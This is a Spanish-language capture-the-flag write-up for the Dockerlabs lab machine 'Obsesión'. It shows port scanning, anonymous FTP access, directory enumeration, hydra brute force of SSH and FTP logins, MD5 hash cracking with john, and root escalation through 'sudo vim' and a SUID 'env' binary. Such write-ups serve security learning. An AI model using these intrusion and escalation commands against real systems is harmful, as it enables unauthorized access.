# Dockerlabs — Obsesión

> **Máquina:** Obsesión
> **Plataforma:** [Dockerlabs](https://dockerlabs.es/)
> **IP:** 172.17.0.2
> **Dificultad:** Fácil / Media
> **Autor:** russ0ski

## Resumen

Máquina de Dockerlabs centrada en la enumeración, fuerza bruta de credenciales y la explotación de un binario con permisos inseguros. El flujo de ataque es el siguiente:

1. **Reconocimiento** de puertos y servicios.
2. **FTP anónimo** y **enumeración web** (directorios ocultos).
3. Descubrimiento del usuario `russoski`.
4. **Fuerza bruta** con `hydra` + `rockyou` → credenciales `russoski:iloveme`.
5. **Escalada de privilegios** vía `sudo vim` (NOPASSWD) o `/usr/bin/env` con SUID.
6. Lectura de la flag final en `/root`.

---

## 1. Reconocimiento

Comprobamos que la máquina está activa y escaneamos los puertos:

```bash
ping -c 3 172.17.0.2
nmap -Pn -T4 --top-ports 100 172.17.0.2
```

**Resultado:**

```text
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
```

Escaneo más profundo para ver versiones y scripts por defecto:

```bash
nmap -Pn -T4 -sV -sC -p 21,22,80 172.17.0.2
```

```text
21/tcp open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rw-r--r--    1 0        0             667 Jun 18  2024 chat-gonza.txt
|_-rw-r--r--    1 0        0             315 Jun 18  2024 pendientes.txt
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))
|_http-title: Russoski Coaching
```

**Servicios detectados:**
- FTP (`vsftpd 3.0.5`) con **login anónimo permitido**.
- SSH.
- Apache HTTP con un sitio llamado *Russoski Coaching*.

---

## 2. FTP anónimo

Entramos en el FTP con el usuario `anonymous`:

```bash
curl -s ftp://172.17.0.2/ -u anonymous:anon
```

Hay dos archivos:

```text
chat-gonza.txt
pendientes.txt
```

### chat-gonza.txt

Conversación de WhatsApp donde Russoski le cuenta a Gonza que le ha hecho un vídeo a una chica llamada *Nágore* y que tiene la **URL guardada en una ruta segura de su ordenador**.

### pendientes.txt

```text
1 Comprar el Voucher de la certificación eJPTv2 cuanto antes!
2 Aumentar el precio de mis asesorías online en la Web!
3 Terminar mi laboratorio vulnerable para la plataforma Dockerlabs!
4 Cambiar algunas configuraciones de mi equipo, creo que tengo ciertos
  permisos habilitados que no son del todo seguros..
```

El punto **4** es una pista clara: hay **permisos inseguros** en el equipo (lo veremos en la escalada).

---

## 3. Enumeración web

### Página principal

```bash
curl -s http://172.17.0.2/
```

Es un sitio estático de *Russoski Coaching*. En el código fuente hay un comentario:

```html
<! -- Utilizando el mismo usuario para todos mis servicios, podré recordarlo fácilmente -->
```

> **Pista:** el mismo usuario se usa para todos los servicios.

### Enumeración de directorios

```bash
gobuster dir -u http://172.17.0.2/ -w /usr/share/wordlists/dirb/common.txt -t 50
```

```text
/backup             (Status: 301)
/important          (Status: 301)
```

### /backup

```bash
curl -s http://172.17.0.2/backup/backup.txt
```

```text
Usuario para todos mis servicios: russoski (cambiar pronto!)
```

**Confirmamos el usuario: `russoski`.**

### /important

```bash
curl -s http://172.17.0.2/important/important.md
```

Es el *Manifiesto Hacker* (decoy). Más adelante veremos que en ese directorio también hay un archivo oculto muy relevante.

---

## 4. Acceso inicial — fuerza bruta

Tenemos el usuario `russoski` y servicios FTP y SSH. Probamos con `hydra` y el diccionario `rockyou`:

```bash
hydra -l russoski -P rockyou.txt ssh://172.17.0.2 -t 16 -f
hydra -l russoski -P rockyou.txt ftp://172.17.0.2 -t 20 -f
```

**Resultado:**

```text
[22][ssh] host: 172.17.0.2   login: russoski   password: iloveme
[21][ftp] host: 172.17.0.2   login: russoski   password: iloveme
```

**Credenciales:** `russoski:iloveme`

---

## 5. Shell como russoski

Nos conectamos por SSH:

```bash
ssh russoski@172.17.0.2
```

```text
russoski@84e892480b72:~$ id
uid=1001(russoski) gid=1001(russoski) groups=1001(russoski),100(users)
```

### .bash_history

El historial de bash del usuario contiene un rastro de la ruta seguida por el propio autor para montar la máquina:

```text
cat .root-passwd.txt
sudo -l
chmod u+s /usr/bin/env
sudo vim -c ':!/bin/sh'
find / -perm -4000 2>/dev/null
/usr/bin/env /bin/sh -p
```

Esto nos confirma los vectores de escalada:
- `sudo vim` con NOPASSWD.
- `/usr/bin/env` con bit SUID.

### /var/www/html/important/.root-passwd.txt

Accedemos al archivo oculto que mencionaba el historial:

```bash
cat /var/www/html/important/.root-passwd.txt
```

```text
Anuar brother, por aquí te dejo la clave de root como dijimos, arréglame eso en cuanto puedas y ya sabes borra este archivo
apenas ya no lo necesites, que yo lo tengo guardado en KeePassXC, ah y que nadie excepto tú entre a la carpeta "/root"!

aac0a9daa4185875786c9ed154f0dece (te lo he hasheado por si las moscas)
```

La contraseña de root está **hasheada en MD5**. La guardamos y la craqueamos:

```bash
echo "aac0a9daa4185875786c9ed154f0dece" > hash.txt
john --format=raw-md5 --wordlist=rockyou.txt hash.txt
```

```text
fucker           (?)
```

**Password root:** `fucker`

---

## 6. Escalada de privilegios

### Comprobamos permisos

```bash
sudo -l
```

```text
User russoski may run the following commands:
    (root) NOPASSWD: /usr/bin/vim
```

**Podemos ejecutar `vim` como root sin contraseña.** También vemos el SUID:

```bash
ls -la /usr/bin/env
```

```text
-rwsr-xr-x 1 root root 48072 ... /usr/bin/env
```

### Vía 1 — sudo vim (GTFOBins)

```bash
sudo vim -c ':!/bin/sh'
```

Obtendremos una shell como `root`:

```text
# id
uid=0(root) gid=0(root) groups=0(root)
```

### Vía 2 — SUID /usr/bin/env

```bash
/usr/bin/env /bin/sh -p
```

```text
# id
uid=1001(russoski) gid=1001(russoski) euid=0(root)
```

### Vía 3 — su root con la contraseña craqueada

```bash
su root
Password: fucker
```

```text
root@84e892480b72:/# id
uid=0(root) gid=0(root) groups=0(root)
```

---

## 7. Flag

Listamos el directorio `/root`:

```bash
ls -la /root
```

```text
-rw-r--r-- 1 root root  84 Jun 17  2024 Video-Nagore-Fernandez.txt
```

```bash
cat /root/Video-Nagore-Fernandez.txt
```

```text
Al fin lo terminé! es tan hermosa.. <3

https://www.youtube.com/shorts/_v8GzGReTAk
```

La flag hace referencia a la **obsesión** de Russoski con *Nágore Fernández*, el vídeo que mencionaba en la conversación con Gonza y que estaba guardado "en una ruta segura" de su ordenador.

---

## Conclusión

| Fase | Detalle |
|------|---------|
| Reconocimiento | FTP, SSH, HTTP |
| FTP anónimo | chat-gonza.txt, pendientes.txt (pistas) |
| Enumeración web | `/backup`, `/important` |
| Usuario | `russoski` |
| Credenciales | `russoski:iloveme` (hydra + rockyou) |
| Escalada | `sudo vim` NOPASSWD / `/usr/bin/env` SUID / password root `fucker` |
| Flag | `/root/Video-Nagore-Fernandez.txt` |
